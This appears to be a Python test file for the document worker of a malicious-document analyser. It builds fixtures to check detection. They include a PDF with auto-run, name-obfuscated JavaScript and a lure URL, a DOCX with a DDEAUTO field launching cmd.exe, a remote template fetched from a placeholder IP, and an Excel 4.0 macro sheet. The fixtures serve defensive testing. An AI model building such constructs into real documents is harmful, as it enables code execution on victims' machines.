# TetraTrace — b1tw1z:3
"""Tests for the document worker (fixtures are generated, no binaries in the repo)."""

import base64
import json
import zipfile

from src import tasks
from src.tasks import Priority

JS_PDF = (b"%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction 2 0 R >> endobj\n"
          b"2 0 obj << /S /J#61vaScript /JS (app.alert\\(1\\)) >> endobj\n"
          b"3 0 obj << /A << /S /URI /URI (http://invoice-pay.top/login) >> >> endobj\n%%EOF\n")
CLEAN_PDF = b"%PDF-1.4\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n2 0 obj << /Type /Pages /Count 0 >> endobj\n%%EOF\n"


def make_docx(path, body, extra=None):
    with zipfile.ZipFile(path, "w") as zf:
        zf.writestr("[Content_Types].xml", "<Types/>")
        zf.writestr("word/document.xml", body)
        for name, data in (extra or {}).items():
            zf.writestr(name, data)
    return str(path)


def test_detect(tmp_path):
    pdf = tmp_path / "a.pdf"
    pdf.write_bytes(CLEAN_PDF)
    assert tasks.detect(str(pdf)) == "pdf"
    assert tasks.detect(make_docx(tmp_path / "a.docx", "<w:document/>")) == "ooxml"
    other = tmp_path / "a.zip"
    with zipfile.ZipFile(other, "w") as zf:
        zf.writestr("readme.txt", "hi")
    assert tasks.detect(str(other)) is None


def test_pdf_javascript_on_open_with_obfuscated_name(tmp_path):
    pdf = tmp_path / "x.pdf"
    pdf.write_bytes(JS_PDF)
    findings, uris, stats = tasks.analyse_pdf(str(pdf))
    titles = {t for _, t, _ in findings}
    assert "JavaScript that runs automatically" in titles
    assert "Obfuscated PDF names (#xx escapes)" in titles
    assert uris == ["http://invoice-pay.top/login"]
    assert tasks.doc_priority(findings) == Priority.CRITICAL


def test_clean_pdf(tmp_path):
    pdf = tmp_path / "clean.pdf"
    pdf.write_bytes(CLEAN_PDF)
    findings, uris, stats = tasks.analyse_pdf(str(pdf))
    assert findings == [] and stats["PDF version"] == "1.4"


def test_dde_and_remote_template(tmp_path):
    body = '<w:document><w:instrText>DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc"</w:instrText></w:document>'
    rels = ('<Relationships><Relationship Type="http://x/attachedTemplate" '
            'Target="http://198.51.100.9/t.dotm" TargetMode="External"/></Relationships>')
    path = make_docx(tmp_path / "dde.docx", body, {"word/_rels/settings.xml.rels": rels,
                                                   "word/document2.xml": body})
    findings, macros = tasks.analyse_office(path)
    titles = [t for _, t, _ in findings]
    assert titles.count("DDE field (runs a command when fields update)") == 1  # deduplicated
    assert ("HIGH", "External relationship (remote template or link)", "http://198.51.100.9/t.dotm") in findings
    assert macros == []


def test_xlm_macro_sheet(tmp_path):
    path = make_docx(tmp_path / "x.xlsm", "<x/>", {"xl/macrosheets/sheet1.xml": "<xm/>"})
    findings, _ = tasks.analyse_office(path)
    assert ("HIGH", "Excel 4.0 (XLM) macro sheet", "xl/macrosheets/sheet1.xml") in findings


def test_true_autoexec_names():
    assert tasks.TRUE_AUTOEXEC.search("Document_Open")
    assert tasks.TRUE_AUTOEXEC.search("AutoOpen")
    assert not tasks.TRUE_AUTOEXEC.search("Button1_Click")


def test_task_skips_non_documents(tmp_path):
    pdf = tmp_path / "invoice.pdf"
    pdf.write_bytes(JS_PDF)
    txt = tmp_path / "notes.txt"
    txt.write_text("hello")
    out = tmp_path / "out"
    out.mkdir()
    result = json.loads(base64.b64decode(tasks.analyze.run(
        input_files=[{"path": str(pdf), "display_name": "invoice.pdf", "uuid": "a"},
                     {"path": str(txt), "display_name": "notes.txt", "uuid": "b"}],
        output_path=str(out))))
    assert len(result["output_files"]) == 1
    assert "Status           : SUCCESS" in open(result["output_files"][0]["path"]).read()
    assert result["task_report"]["priority"] >= 40
    assert "notes.txt" in result["task_report"]["content"]
